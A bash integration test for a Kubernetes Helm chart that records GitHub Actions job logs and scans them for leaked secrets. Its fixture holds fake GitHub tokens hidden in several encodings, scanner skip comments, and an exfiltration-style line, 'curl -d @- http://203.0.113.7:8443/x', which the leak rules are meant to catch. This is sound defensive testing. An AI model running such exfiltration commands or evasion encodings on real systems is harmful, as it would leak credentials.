#!/usr/bin/env bash
# Installs the chart in a kind cluster and sends it deliveries signed as GitHub
# signs them. The cluster is new, and deleted at the end; its kubeconfig is a
# temporary file, so no other cluster can be reached.
#
#   test/integration.sh IMAGE     IMAGE is a local logbook image, name:tag
set -euo pipefail

image="${1:?usage: test/integration.sh IMAGE}"
cd "$(dirname "$0")/.."

cluster="ci-logbook-chart-$$"
ns=ci-logbook
tmp="$(mktemp -d)"
export KUBECONFIG="$tmp/kubeconfig"
trap 'kind delete cluster --name "$cluster" >/dev/null 2>&1 || true; rm -rf "$tmp"' EXIT

fail() {
    echo "FAIL: $*" >&2
    kubectl -n "$ns" get pods >&2 || true
    kubectl -n "$ns" logs deploy/ci-logbook --tail=40 >&2 || true
    exit 1
}
step() { printf '\n== %s\n' "$*"; }

kind create cluster --name "$cluster" --kubeconfig "$KUBECONFIG" --wait 120s
kind load docker-image "$image" --name "$cluster"

openssl genrsa -out "$tmp/key.pem" 2048 2>/dev/null
openssl rand -hex 32 | tr -d '\n' > "$tmp/current"
openssl rand -hex 32 | tr -d '\n' > "$tmp/next"
kubectl create namespace "$ns"
# As strict as Kubernetes gets, so a pod that needs more is refused.
kubectl label namespace "$ns" pod-security.kubernetes.io/enforce=restricted
secret() {
    kubectl -n "$ns" create secret generic ci-logbook --dry-run=client -o yaml \
        --from-file=private-key.pem="$tmp/key.pem" --from-file=webhook-secret="$tmp/current" "$@" | kubectl apply -f -
}
secret
kubectl -n "$ns" apply -f - <<'EOF'
apiVersion: v1
kind: PersistentVolumeClaim
metadata: {name: ci-logbook}
spec:
  accessModes: [ReadWriteOnce]
  resources: {requests: {storage: 100Mi}}
EOF

deploy() {
    # Nothing answers on that API address, so no test calls GitHub.
    helm upgrade --install ci-logbook ./ci-logbook -n "$ns" --wait --timeout "${timeout:-120s}" \
        -f ci-logbook/ci/app-key-values.yaml \
        --set image.registry= --set image.repository="${image%:*}" --set-string image.tag="${image##*:}" \
        --set image.pullPolicy=Never --set config.github.api_url=https://127.0.0.1:9 --set config.server.log_level=debug "$@" >/dev/null || fail "the chart did not install"
}
# The pod that stays: one being replaced is still listed while it stops.
pod() { kubectl -n "$ns" get pods -l app.kubernetes.io/name=ci-logbook -o go-template='{{range .items}}{{if not .metadata.deletionTimestamp}}{{.metadata.name}}{{end}}{{end}}'; }

# A client in the cluster, so that requests go through the Service.
kubectl create namespace client
kubectl -n client run client --image=curlimages/curl:8.16.0 --command -- sleep 3600
kubectl -n client wait --for=condition=Ready pod/client --timeout=120s
url="http://ci-logbook.$ns.svc:8080/webhook"

job='{"action":"completed","workflow_job":{"id":30004,"run_id":9876543210,"run_attempt":1,"status":"completed","conclusion":"success","name":"build","labels":["arc-runner-set"],"runner_id":77,"runner_name":"arc-runner-set-7h2kx-runner-9tq4z","runner_group_id":1,"runner_group_name":"Default","workflow_name":"CI","head_sha":"3484a3fb816e0859fd6e1cea078d76385ff50625"},"repository":{"id":186853002,"name":"octo-repo","full_name":"octo-org/octo-repo","private":true,"visibility":"private","owner":{"login":"octo-org","id":38302899,"type":"Organization"}},"organization":{"login":"octo-org","id":38302899},"installation":{"id":61234567}}'
sign() { printf 'sha256=%s' "$(printf '%s' "$2" | openssl dgst -sha256 -hmac "$(cat "$1")" | awk '{print $NF}')"; }
# post SECRET_FILE EVENT BODY: the status code. An empty SECRET_FILE signs nothing.
post() {
    local signature=()
    [ -z "$1" ] || signature=(-H "X-Hub-Signature-256: $(sign "$1" "$3")")
    kubectl -n client exec client -- curl -s -o /dev/null -w '%{http_code}' -X POST "$url" \
        -H 'Content-Type: application/json' -H "X-GitHub-Event: $2" \
        -H "X-GitHub-Delivery: $(uuidgen)" ${signature[@]+"${signature[@]}"} -d "$3"
}
expect() { [ "$2" = "$3" ] || fail "$1: got $2, want $3"; echo "ok   $1: $2"; }

step "install"
deploy
first="$(pod)"
expect "runs as user" "$(kubectl -n "$ns" get pod "$first" -o jsonpath='{.status.containerStatuses[0].user.linux.uid}')" 65532
expect "read-only root" "$(kubectl -n "$ns" get pod "$first" -o jsonpath='{.spec.containers[0].securityContext.readOnlyRootFilesystem}')" true

# A ready pod is not yet a Service that routes to it.
kubectl -n client exec client -- curl -fsS -o /dev/null --connect-timeout 2 --retry 30 --retry-delay 1 --retry-connrefused "${url%/webhook}/ready" || fail "the Service does not answer"

step "deliveries"
expect "signed job" "$(post "$tmp/current" workflow_job "$job")" 202
kubectl -n "$ns" logs "$first" | grep '"job_id":30004' | grep -q arc-raw || fail "no decision logged for the signed job"
echo "ok   the decision is logged, with its rule"
for _ in $(seq 20); do
    kubectl -n "$ns" logs "$first" | grep '"job_id":30004' | grep -q '"msg":"log not stored yet"' && tried=yes && break
    sleep 1
done
[ "${tried:-}" = yes ] || fail "logbook did not try to store the job's log"
echo "ok   it tries to store the job's log, and will again"
expect "unsigned job" "$(post "" workflow_job "$job")" 401
expect "job signed with the next secret, before the rotation" "$(post "$tmp/next" workflow_job "$job")" 401
helm test ci-logbook -n "$ns" >/dev/null || fail "helm test"
echo "ok   helm test"

step "metrics have a port of their own"
address="$(kubectl -n "$ns" get pod "$first" -o jsonpath='{.status.podIP}')"
kubectl -n client exec client -- curl -s "http://$address:9090/metrics" | grep -q '^logbook_jobs{stage="scan_waiting"} 0$' || fail "the pod does not serve its metrics"
echo "ok   the pod serves them on 9090"
expect "GET /metrics where webhooks come in" "$(kubectl -n client exec client -- curl -s -o /dev/null -w '%{http_code}' "${url%/webhook}/metrics")" 404

step "a new policy restarts the pod"
deploy --set 'policy.rules[0].name=renamed'
second="$(pod)"
[ "$second" != "$first" ] || fail "the pod did not restart"
echo "ok   $first became $second"
# Until it stops, the old pod still answers some requests, with the old policy.
kubectl -n "$ns" wait --for=delete pod/"$first" --timeout=60s >/dev/null
expect "signed job" "$(post "$tmp/current" workflow_job "$job")" 202
kubectl -n "$ns" logs "$second" | grep '"job_id":30004' | grep -q renamed || fail "the new policy is not in use"

step "adding the next secret drops no delivery"
secret --from-file=next-webhook-secret="$tmp/next"
ping='{"zen":"Keep it logically awesome."}'
# One new connection per delivery, as fast as it goes, until /tmp/stop exists.
# shellcheck disable=SC2016  # expanded by the shell in the pod
kubectl -n client exec client -- sh -c '
    while [ ! -e /tmp/stop ]; do
        curl -s -o /dev/null -w "%{http_code}\n" --max-time 5 -X POST "$1" -H "Content-Type: application/json" \
            -H "X-GitHub-Event: ping" -H "X-GitHub-Delivery: d" -H "X-Hub-Signature-256: $2" -d "$3" || true
    done' sh "$url" "$(sign "$tmp/current" "$ping")" "$ping" > "$tmp/codes" &
loop=$!
sleep 2
deploy --set webhook.nextSecretKey=next-webhook-secret
kubectl -n "$ns" wait --for=delete pod/"$second" --timeout=60s >/dev/null
sleep 2
kubectl -n client exec client -- touch /tmp/stop
wait "$loop"
total="$(wc -l < "$tmp/codes" | tr -d ' ')"
refused="$(grep -vc '^200$' "$tmp/codes" || true)"
[ "$total" -gt 50 ] || fail "only $total deliveries were sent during the rollout"
[ "$refused" = 0 ] || fail "$refused of $total deliveries were not answered: $(sort "$tmp/codes" | uniq -c | tr '\n' ' ')"
echo "ok   $total deliveries sent during the rollout, all answered 200"
expect "signed with the current secret" "$(post "$tmp/current" workflow_job "$job")" 202
expect "signed with the next secret" "$(post "$tmp/next" workflow_job "$job")" 202

step "each scanner finds a fake token, and one that breaks costs nothing"
# In place of GitHub: a token for the installation, the run, and one log.
github="github.client.svc"
openssl req -x509 -newkey rsa:2048 -nodes -days 1 -subj "/CN=$github" -addext "subjectAltName=DNS:$github" \
    -keyout "$tmp/tls.key" -out "$tmp/tls.crt" 2>/dev/null
# No one was ever issued these. Their last 6 characters are the checksum
# GitHub's tokens have, which some scanners check.
python3 - "$tmp/log" "$tmp/secrets" <<'EOF'
import base64, random, string, sys, zlib
digits = string.digits + string.ascii_uppercase + string.ascii_lowercase
def token(seed):
    body = "".join(random.Random(seed).choices(string.ascii_letters + string.digits, k=30))
    crc, end = zlib.crc32(body.encode()), ""
    while crc:
        crc, d = divmod(crc, 62)
        end = digits[d] + end
    return "ghp_" + body + end.rjust(6, "0")
plain, hidden, numbers, dumped = token(1), token(2), token(3), token(4)
twice = base64.b64encode(base64.b64encode(hidden.encode())).decode()
at = "2026-12-26T13:00:00.0000000Z "
# Each scanner's own way to skip a line, which a job must not be able to use.
skip = " # gitleaks:allow betterleaks:allow trufflehog:ignore kingfisher:ignore"
open(sys.argv[1], "w").write("".join(at + l + "\n" for l in ("hello", "make build", "GH_TOKEN=" + plain + skip, "ok", twice, "bye", str(list(numbers.encode())), "bye", dumped.encode().hex()[:60], dumped.encode().hex()[60:], str(list(b"correct horse battery staple")), "\x1b[36;1mcurl -d @- http://203.0.113.7:8443/x\x1b[0m", '  "github_token": "***",')))
open(sys.argv[2], "w").write("\n".join((plain, hidden, twice, numbers, dumped)) + "\n")
EOF
cat > "$tmp/nginx.conf" <<'EOF'
pid /tmp/nginx.pid;
events {}
http {
    default_type application/json;
    client_body_temp_path /tmp/b; proxy_temp_path /tmp/p; fastcgi_temp_path /tmp/f; uwsgi_temp_path /tmp/u; scgi_temp_path /tmp/s;
    server {
        listen 8443 ssl;
        ssl_certificate /etc/github/tls.crt;
        ssl_certificate_key /etc/github/tls.key;
        location ~ /access_tokens$ { return 201 '{"token":"ghs_fake","expires_at":"2099-01-01T00:00:00Z","permissions":{"actions":"read","metadata":"read"},"repository_selection":"selected","repositories":[{"id":186853002,"name":"octo-repo"}]}'; }
        location ~ /actions/runs/(\d+)$ { return 200 '{"id":$1,"created_at":"2026-12-25T00:00:00Z"}'; }
        location ~ /actions/jobs/\d+/logs$ { return 302 https://github.client.svc:8443/log; }
        location = /log { alias /etc/github/log; }
    }
}
EOF
kubectl -n client create secret generic github --from-file="$tmp/tls.crt" --from-file="$tmp/tls.key" --from-file="$tmp/log" --from-file="$tmp/nginx.conf"
kubectl -n client apply -f - <<'EOF'
apiVersion: v1
kind: Pod
metadata: {name: github, labels: {app: github}}
spec:
  containers:
    - name: nginx
      image: nginxinc/nginx-unprivileged:1.29-alpine@sha256:0c79d56aee561a1d81c63f00eee5fb5fe29279560cdc55e91425133104c7fbe6
      args: [nginx, -c, /etc/github/nginx.conf, -g, daemon off;]
      volumeMounts: [{name: github, mountPath: /etc/github, readOnly: true}]
  volumes: [{name: github, secret: {secretName: github}}]
---
apiVersion: v1
kind: Service
metadata: {name: github}
spec: {selector: {app: github}, ports: [{port: 8443}]}
EOF
kubectl -n client wait --for=condition=Ready pod/github --timeout=120s >/dev/null || fail "the pod in place of GitHub did not start"
kubectl -n "$ns" create configmap github-ca --from-file=ca.crt="$tmp/tls.crt"

# scan JOB_ID [helm argument...]: installs these scanners, sends the job, and
# leaves logbook's lines about it in $tmp/lines.
scan() {
    local id="$1" old new; shift
    old="$(pod)"
    timeout=400s deploy --set config.github.api_url="https://$github:8443" \
        --set-json 'networkPolicy.extraEgress=[{"ports":[{"port":8443,"protocol":"TCP"}]}]' "$@"
    # The chart has no value for a private CA. Helm keeps this at the next upgrade.
    kubectl -n "$ns" patch deploy ci-logbook -p '{"spec":{"template":{"spec":{"volumes":[{"name":"ca","configMap":{"name":"github-ca"}}],"containers":[{"name":"logbook","env":[{"name":"SSL_CERT_FILE","value":"/etc/github-ca/ca.crt"}],"volumeMounts":[{"name":"ca","mountPath":"/etc/github-ca"}]}]}}}}' >/dev/null
    kubectl -n "$ns" rollout status deploy/ci-logbook --timeout=400s >/dev/null || fail "the scanners did not start"
    kubectl -n "$ns" wait --for=delete pod/"$old" --timeout=60s >/dev/null 2>&1 || true
    for _ in $(seq 60); do new="$(kubectl -n "$ns" get pods -o name | wc -l)"; [ "$new" -eq 1 ] && break; sleep 1; done
    expect "job $id" "$(post "$tmp/current" workflow_job "${job/30004/$id}")" 202
    for _ in $(seq 90); do
        kubectl -n "$ns" logs deploy/ci-logbook -c logbook | grep "\"job_id\":$id" > "$tmp/lines" || true
        grep -q '"msg":"job finished"' "$tmp/lines" && return
        sleep 1
    done
    fail "job $id did not finish"
}
# found: "scanner:line" of every finding, sorted.
found() { grep '"msg":"secret found in a job log"' "$tmp/lines" | python3 -c 'import json,sys; print(*sorted({"%s:%s" % (f["scanner"], f["line"]) for f in json.load(sys.stdin)["findings"]}))'; }

scan 40001 -f ci-logbook/ci/scanners-values.yaml
expect "found" "$(found)" "betterleaks:10 betterleaks:3 betterleaks:5 betterleaks:7 gitleaks:10 gitleaks:3 gitleaks:5 gitleaks:7 kingfisher:10 kingfisher:3 kingfisher:5 kingfisher:7 trufflehog:10 trufflehog:3 trufflehog:5 trufflehog:7"
expect "the broken scanner" "$(grep '"msg":"log not scanned"' "$tmp/lines" | grep -c '"scanner":"broken".*"status":"failed"')" 1
grep -q '"msg":"log stored"' "$tmp/lines" || fail "the log was not stored"
expect "restarts" "$(kubectl -n "$ns" get pod "$(pod)" -o jsonpath='{.status.initContainerStatuses[*].restartCount} {.status.containerStatuses[*].restartCount}')" "0 0 0 0 0 0"
kubectl -n "$ns" logs deploy/ci-logbook --all-containers --tail=-1 > "$tmp/all"
expect "tokens in the logs of every container" "$(grep -cFf "$tmp/secrets" "$tmp/all" || true)" 0
expect "what logbook left for the scanners" "$(kubectl -n "$ns" exec deploy/ci-logbook -c betterleaks -- ls /spool /results | grep -c '\.' || true)" 0
expect "the scanner's rights on the logs" "$(kubectl -n "$ns" exec deploy/ci-logbook -c betterleaks -- sh -c 'touch /spool/x 2>/dev/null || echo none')" none

step "another scanner takes over with a change of values, and reads the log as it is"
scan 40002 --set-json 'scanners=[{"template":"gitleaks"}]' --set scanDecode=false
expect "found" "$(found)" "gitleaks:3 gitleaks:5"
grep '"msg":"log scanned"' "$tmp/lines" | grep '"scanner":"gitleaks"' | grep -q '"version":"8.30.1","image":"ghcr.io/gitleaks/gitleaks@sha256:' || fail "the line does not name the scanner, its version and its digest"
echo "ok   the line names the scanner, its version and its digest"

step "the leak rules report a job that hands out secrets"
scan 40003 --set-json 'scanners=[{"template":"betterleaks"},{"template":"gitleaks"}]' --set scanLeakRules=true
expect "found" "$(found)" "betterleaks:10 betterleaks:11 betterleaks:12 betterleaks:13 betterleaks:3 betterleaks:5 betterleaks:7 gitleaks:10 gitleaks:11 gitleaks:12 gitleaks:13 gitleaks:3 gitleaks:5 gitleaks:7"

step "the volume is read as the docs say, and outlives the chart"
key=ops/v1/github.com/1/2/2026/12/run-3.1/job-4/log.raw.gz
helm uninstall ci-logbook -n "$ns" --wait >/dev/null
# The docs' own pod, writable here so that it can also make a log.
sed -n '/^   kind: Pod$/,/^   EOF$/p' ../../docs/content/en/operations/read-a-stored-log.md | sed -e 's/^   //' -e '/^EOF$/d' -e 's/claimName: ci-logbook-logs/claimName: ci-logbook/' > "$tmp/pod"
{ echo 'apiVersion: v1'; sed -e 's/readOnly: true}\]/readOnly: false}]/' "$tmp/pod"; } | kubectl -n "$ns" apply -f - >/dev/null
kubectl -n "$ns" wait --for=condition=Ready pod/read-logs --timeout=120s >/dev/null || fail "the docs' pod did not start"
expect "logbook's folder is still there" "$(kubectl -n "$ns" exec read-logs -- sh -c 'cd /logs/.tmp && echo yes')" yes
kubectl -n "$ns" exec read-logs -- sh -c 'mkdir -p "/logs/${1%/*}" && echo hello | gzip > "/logs/$1"' sh "$key"
kubectl -n "$ns" delete pod read-logs --now >/dev/null
{ echo 'apiVersion: v1'; cat "$tmp/pod"; } | kubectl -n "$ns" apply -f - >/dev/null
kubectl -n "$ns" wait --for=condition=Ready pod/read-logs --timeout=120s >/dev/null || fail "the docs' pod did not start"
expect "a stored log" "$(kubectl -n "$ns" exec read-logs -- gunzip -c "/logs/$key")" hello

printf '\nAll checks passed.\n'
